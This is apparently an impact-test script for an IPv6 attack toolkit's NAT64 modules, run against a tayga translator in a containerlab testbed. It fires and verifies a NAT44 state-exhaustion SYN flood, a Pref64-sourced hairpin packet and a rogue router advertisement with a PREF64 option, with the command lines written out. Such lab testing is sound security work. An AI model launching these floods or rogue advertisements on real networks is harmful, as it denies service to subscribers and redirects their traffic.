#!/usr/bin/env bash
# ptjanus6 NAT64 IMPACT tests (classic stateful NAT64 on plain Linux - tayga SIIT + MASQUERADE).
#
# For each nat64 module: snapshot the live translator state, fire the attack from the attacker
# node, re-snapshot, and assert the documented success signal actually happened on a REAL NAT64
# datapath (tayga userspace SIIT over a TUN + CGN NAT44 via iptables MASQUERADE + nf_conntrack).
# This proves effect on a live translator - not just that the packet is well-formed.
#
# Usage (after `sudo clab deploy -t nat64.clab.yml`):  sudo bash impact.sh
# Runtime ~2 min: scapy sends each frame on its own socket (~48 ms), so the pool-exhaust floods
# (hundreds-to-thousands of frames) dominate the wall time.
set -uo pipefail

LAB=ptjanus6-nat64
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

# NAT64 addressing (mirrors nat64.clab.yml)
PREF64=64:ff9b::/96            # the NAT64 translation prefix (RFC 6052 Well-Known Prefix)
NAT64_V6=2001:db8:64::1        # translator access-side IPv6 (client route / attacker next-hop)
CLIENT_V6=2001:db8:64::2       # IPv6-only victim behind the NAT64
SERVER_V4=100.64.0.1           # IPv4-only server past the translator's v4 uplink (CGN space)
MASQ_V4=100.64.0.254           # translator's public (MASQUERADE) uplink address

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

# start a bounded tcpdump capture on a node; $1 node $2 iface $3 bpf $4 outfile $5 seconds
cap_start(){ local n=$1 ifc=$2 bpf=$3 out=$4 secs=$5
             onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -ln -i $ifc '$bpf' > $out 2>&1"; }

# `conntrack -L -f ipv4` is the shared NAT44 state (the translated/MASQUERADE'd pool). grep -c
# prints the count but EXITS 1 at 0, so we pipe through `head -1` (always exit 0, one line) and
# let the caller default an empty result via ${VAR:-0}.
ct_v4(){ onsh nat64 "conntrack -L -f ipv4 2>/dev/null | wc -l | head -1"; }

echo "== facts =="
NAT64_MAC=$(on nat64 cat /sys/class/net/eth1/address | tr -d '\r')
ATT_LL=$(onsh attacker "ip -6 addr show dev eth1 scope link | grep -oE 'fe80[0-9a-f:]+' | head -1")
# Synthesise the NAT64 address of the v4 server with the toolkit's own embed_ipv4 (RFC 6052 /96).
SRV64=$(on attacker python3 -c "from ptjanus6.core import wire; print(wire.embed_ipv4('$PREF64','$SERVER_V4'))" | tr -d '\r')
echo "  NAT64 ${NAT64_V6} (mac ${NAT64_MAC})  Pref64 ${PREF64}  client6 ${CLIENT_V6}  attacker-ll ${ATT_LL}"
echo "  server4 ${SERVER_V4}  -> NAT64 addr ${SRV64}   MASQUERADE public ${MASQ_V4}"

echo "== (re)start the tayga NAT64 translator daemon on the nat64 node =="
on nat64 pkill -f 'tayga -d' 2>/dev/null || true
sleep 1
onbg nat64 sh -c 'tayga -d -c /etc/tayga.conf > /tmp/tayga.log 2>&1'
sleep 2
echo "  tayga process:"; onsh nat64 "ps -o pid,args 2>/dev/null | grep -v grep | grep 'tayga -d' | sed 's/^/    /'"
echo "  tayga TUN + SIIT routes:"; on nat64 ip -o link show nat64 | sed 's/^/    /'
onsh nat64 "ip -6 route show 64:ff9b::/96 | sed 's/^/    /'"
onsh nat64 "iptables -t nat -S POSTROUTING | grep MASQUERADE | sed 's/^/    /'"

# ---------------------------------------------------------------- 0. baseline (translator live)
# Confirm a LEGIT IPv6-only client->IPv4-server flow translates first, so the attack deltas are
# a clean signal against a known-good NAT64 datapath.
echo "== baseline: legit client6 -> server4 THROUGH the NAT64 (ping ${SRV64}) =="
onsh nat64 "conntrack -F 2>/dev/null"
on client6 ping -c1 -W2 "$SRV64" >/dev/null 2>&1 || true   # warm ND to the gateway
cap_start server4 eth1 "icmp" /tmp/base.cap 8
sleep 1
BASE_PING=$(on client6 ping -c3 -W3 "$SRV64" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
sleep 1
BASE_SRV=$(onsh server4 "grep -c '${MASQ_V4} > ${SERVER_V4}' /tmp/base.cap 2>/dev/null | head -1")
echo "  client6 ping received=${BASE_PING}/3 ; server4 saw ${BASE_SRV} translated echo(es) from ${MASQ_V4}"
onsh nat64 "conntrack -L -f ipv4 2>/dev/null | grep -E 'icmp' | head -1 | sed 's/^/    ct: /'"
if [ "${BASE_PING:-0}" -ge 1 ] && [ "${BASE_SRV:-0}" -ge 1 ]; then
  ok "NAT64 datapath live: client6's IPv6 flow was SIIT-translated + NAT44'd to server4 and round-tripped"
else no "baseline NAT64 flow did NOT work - fix the lab before trusting the attack deltas"; fi

# ---------------------------------------------------------------- 1. nat64-pool-exhaust (3.1)
# Flood many distinct translated flows (random IPv6 sources, random ports) at the NAT64 address
# of server4. Each distinct IPv6 source -> a tayga dynamic-pool IPv4 -> a MASQUERADE/conntrack
# binding on the shared public IPv4. server4 silently drops the TCP (clab yml), so each flow
# leaves a HALF-OPEN (SYN_SENT) binding => the shared NAT44 state table climbs sharply.
echo "== nat64-pool-exhaust (flood distinct translated flows -> shared NAT44 state) =="
onsh nat64 "conntrack -F 2>/dev/null"
BEFORE=$(ct_v4)
echo "  NAT44 (ipv4) conntrack entries BEFORE: ${BEFORE}"
on attacker $PT nat64 pool-exhaust -i eth1 --attack --i-am-authorized \
   --target "$PREF64" --prefix "$PREF64" --v4-dst "$SERVER_V4" \
   --proto tcp-syn --dport 80 --num 1000 \
   --gateway "$NAT64_V6" --router-mac "$NAT64_MAC" -c 1 >/tmp/exhaust.log 2>&1
grep -iE 'attack:' /tmp/exhaust.log | head -1 | sed 's/^/    /' 2>/dev/null || true
AFTER=$(ct_v4)
echo "  NAT44 (ipv4) conntrack entries AFTER : ${AFTER}  (each = one CGN binding holding a port of the shared public IPv4 ${MASQ_V4})"
onsh nat64 "conntrack -L -f ipv4 -p tcp 2>/dev/null | head -1 | sed 's/^/    ct: /'"
if [ "${AFTER:-0}" -gt 100 ] && [ "${AFTER:-0}" -gt $(( BEFORE + 100 )) ]; then
  ok "NAT64 shared NAT44 state climbed sharply ${BEFORE}->${AFTER}: the shared IPv4 port/state pool is being exhausted"
else no "NAT44 state did not climb as expected (${BEFORE}->${AFTER})"; fi

# Demonstrate subscriber-facing DENIAL. nf_conntrack_max is NOT writable in the clab netns
# ("Invalid argument"), so - exactly as in the dslite lab - we install an ARTIFICIAL iptables
# connlimit cap as a labelled stand-in for the RFC 6888 per-translator state budget.
echo "  -- demonstrate 'fresh flow refused' with an ARTIFICIAL state cap (stand-in; see note) --"
CAP=50
onsh nat64 "iptables -I FORWARD -m connlimit --connlimit-above ${CAP} --connlimit-mask 0 -j DROP; conntrack -F 2>/dev/null"
on attacker $PT nat64 pool-exhaust -i eth1 --attack --i-am-authorized \
   --target "$PREF64" --prefix "$PREF64" --v4-dst "$SERVER_V4" \
   --proto tcp-syn --dport 80 --num 400 \
   --gateway "$NAT64_V6" --router-mac "$NAT64_MAC" -c 1 >/dev/null 2>&1
CAPPED=$(ct_v4)
cap_start server4 eth1 "icmp" /tmp/refused.cap 7
sleep 1
REF_PING=$(on client6 ping -c2 -W2 "$SRV64" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
sleep 1
REF_SRV=$(onsh server4 "grep -c '${MASQ_V4} > ${SERVER_V4}' /tmp/refused.cap 2>/dev/null | head -1")
echo "  with cap=${CAP}: NAT44 state pinned at ${CAPPED}; fresh legit client6 flow received=${REF_PING}/2, server4 saw=${REF_SRV}"
if [ "${REF_PING:-1}" -eq 0 ] && [ "${REF_SRV:-1}" -eq 0 ]; then
  ok "a fresh legit client6 flow is REFUSED once the translator state budget is exhausted (cap=${CAP} stand-in)"
else no "legit flow was not refused under the cap (received=${REF_PING}/2, server4=${REF_SRV})"; fi
onsh nat64 "iptables -D FORWARD -m connlimit --connlimit-above ${CAP} --connlimit-mask 0 -j DROP 2>/dev/null; conntrack -F 2>/dev/null"

# ---------------------------------------------------------------- 2. nat64-hairpin (3.2, RFC 6146 5.4)
# A packet whose IPv6 SOURCE is INSIDE Pref64 (an already-translated address) sent to a Pref64
# destination: RFC 6146 Sec 5.4 expects the translator to DROP it (no source-in-prefix / no loop).
# We send exactly that packet and observe what the LIVE translator does - on the translator's own
# TUN (pre-NAT) and at server4 (post-MASQUERADE).
echo "== nat64-hairpin (source inside Pref64 -> RFC 6146 5.4 expects MUST-drop) =="
onsh nat64 "conntrack -F 2>/dev/null"
# Pref64 source embeds a TRANSLATABLE (CGN) IPv4 100.64.0.9, so any drop is the source-in-prefix
# rule itself (not tayga's separate RFC 6052 non-global check, which we show as an info line).
cap_start nat64   nat64 "udp and port 53"     /tmp/hp-tun.cap 6
cap_start server4 eth1  "udp and port 53"     /tmp/hp-srv.cap 6
sleep 1
on attacker $PT nat64 hairpin -i eth1 --attack --i-am-authorized \
   --target "$PREF64" --prefix "$PREF64" --v4-src 100.64.0.9 --v4-dst "$SERVER_V4" \
   --gateway "$NAT64_V6" --router-mac "$NAT64_MAC" -c 1 >/tmp/hairpin.log 2>&1
sleep 2
HP_SRV=$(onsh server4 "grep -c ' > ${SERVER_V4}.53' /tmp/hp-srv.cap 2>/dev/null | head -1")
HP_XLAT=$(onsh nat64 "grep -c '100.64.0.9.* > ${SERVER_V4}.53' /tmp/hp-tun.cap 2>/dev/null | head -1")
echo "  translator TUN: tayga rewrote the in-Pref64 source and emitted an IPv4 100.64.0.9->... : ${HP_XLAT}"
onsh nat64 "grep -aE '64:ff9b::6440:9|100.64.0.9' /tmp/hp-tun.cap 2>/dev/null | head -2 | sed 's/^/    tun: /'" || true
echo "  server4 saw the forwarded (MASQUERADE'd) flow: ${HP_SRV}  (RFC 6146 5.4 would have it be 0)"
if [ "${HP_SRV:-0}" -ge 1 ] || [ "${HP_XLAT:-0}" -ge 1 ]; then
  ok "tayga FORWARDED a Pref64-sourced packet (translated 64:ff9b::6440:9 -> 100.64.0.9 -> server4): RFC 6146 5.4 source-in-prefix drop NOT enforced - a real, observed translator weakness"
else no "no forwarding observed (translator appears to drop source-in-Pref64)"; fi
# Info: a Pref64 source whose embedded IPv4 is NON-GLOBAL (203.0.113.10) IS dropped by tayga -
# but via its RFC 6052 non-global check (ICMPv6 'source failed ingress/egress policy', code 5),
# not a general source-in-Pref64 filter. So tayga's only hairpin-ish guard is incidental.
cap_start server4 eth1 "udp and port 53" /tmp/hp-ng.cap 5
sleep 1
on attacker $PT nat64 hairpin -i eth1 --attack --i-am-authorized \
   --target "$PREF64" --prefix "$PREF64" --v4-src 203.0.113.10 --v4-dst "$SERVER_V4" \
   --gateway "$NAT64_V6" --router-mac "$NAT64_MAC" -c 1 >/dev/null 2>&1
sleep 1.5
HP_NG=$(onsh server4 "grep -c ' > ${SERVER_V4}.53' /tmp/hp-ng.cap 2>/dev/null | head -1")
echo "  [info] non-global Pref64 source (203.0.113.10) forwarded to server4: ${HP_NG}  (tayga drops it via its RFC 6052 non-global check, ICMPv6 code 5 - NOT a source-in-prefix filter)"

# ---------------------------------------------------------------- 3. nat64-pref64-rogue (3.5)
# Attacker multicasts a rogue RA carrying the RFC 8781 PREF64 option advertising the attacker's
# NAT64 prefix. Assert the observable client-side effect: capture the RA at client6 and confirm
# the PREF64 option is present/well-formed on the wire (parsed with scapy), and that client6
# accepted the RA. A plain Linux host does not surface the learned PREF64 anywhere (no clat), so
# we assert the on-wire RA + RA acceptance, honestly.
echo "== nat64-pref64-rogue (rogue RA with the RFC 8781 PREF64 option) =="
ROGUE_PREFIX=2001:db8:66::/96
onsh client6 "ip -6 neigh flush dev eth1 2>/dev/null" || true
onsh client6 "rm -f /tmp/ra.pcapf"
# -U (packet-buffered) so each RA is flushed to the pcap immediately - we parse it below while
# the capture is still open, and a default (buffered) -w file would read back empty.
onbg client6 sh -c "timeout 9 tcpdump -U -w /tmp/ra.pcapf -i eth1 'icmp6 and ip6[40]==134' >/dev/null 2>&1"
sleep 1.5
on attacker $PT nat64 pref64-rogue -i eth1 --attack --i-am-authorized \
   --target "$ROGUE_PREFIX" --prefix "$ROGUE_PREFIX" --lifetime 1800 -c 3 --rate 2 >/tmp/pref64.log 2>&1
sleep 3
echo "  RAs with a PREF64 option captured at client6 (parsed by scapy):"
PREF64_SEEN=$(onsh client6 "python3 - <<'PY' 2>/dev/null
from scapy.all import rdpcap
from scapy.layers.inet6 import ICMPv6NDOptPREF64
try:
    pk = rdpcap('/tmp/ra.pcapf')
except Exception:
    pk = []
n = 0
for p in pk:
    if p.haslayer(ICMPv6NDOptPREF64):
        o = p[ICMPv6NDOptPREF64]
        if n == 0:
            print('    PREF64 option: prefix=%s plc=%s scaledlifetime=%s' % (o.prefix, o.plc, o.scaledlifetime))
        n += 1
print('COUNT=%d' % n)
PY")
echo "$PREF64_SEEN" | grep -v '^COUNT=' || true
NSEEN=$(echo "$PREF64_SEEN" | grep -oE 'COUNT=[0-9]+' | cut -d= -f2)
if [ "${NSEEN:-0}" -ge 1 ] && echo "$PREF64_SEEN" | grep -q 'prefix=2001:db8:66'; then
  ok "rogue PREF64 option (prefix 2001:db8:66::) delivered on-wire to client6 and is well-formed (RFC 8781)"
else no "client6 did not receive a well-formed rogue PREF64 option"; fi
# Bonus victim-side signal: did client6's kernel ACCEPT the RA (install a default via the attacker)?
if onsh client6 "ip -6 route | grep -q \"default via ${ATT_LL}\""; then
  ok "client6 ACCEPTED the rogue RA: installed a default route via the attacker ${ATT_LL}"
else echo "  [info] no default via attacker (router-lifetime/precedence dependent); on-wire PREF64 asserted above"
     onsh client6 "ip -6 route | grep -i 'default\|2001:db8:66' | sed 's/^/    /'" || true; fi
echo "  [note] a plain Linux host exposes no learned-NAT64-prefix state (clatd would consume the PREF64); on-wire delivery + RA acceptance is the honest client-side signal here."

echo ""
echo "==================== NAT64 IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
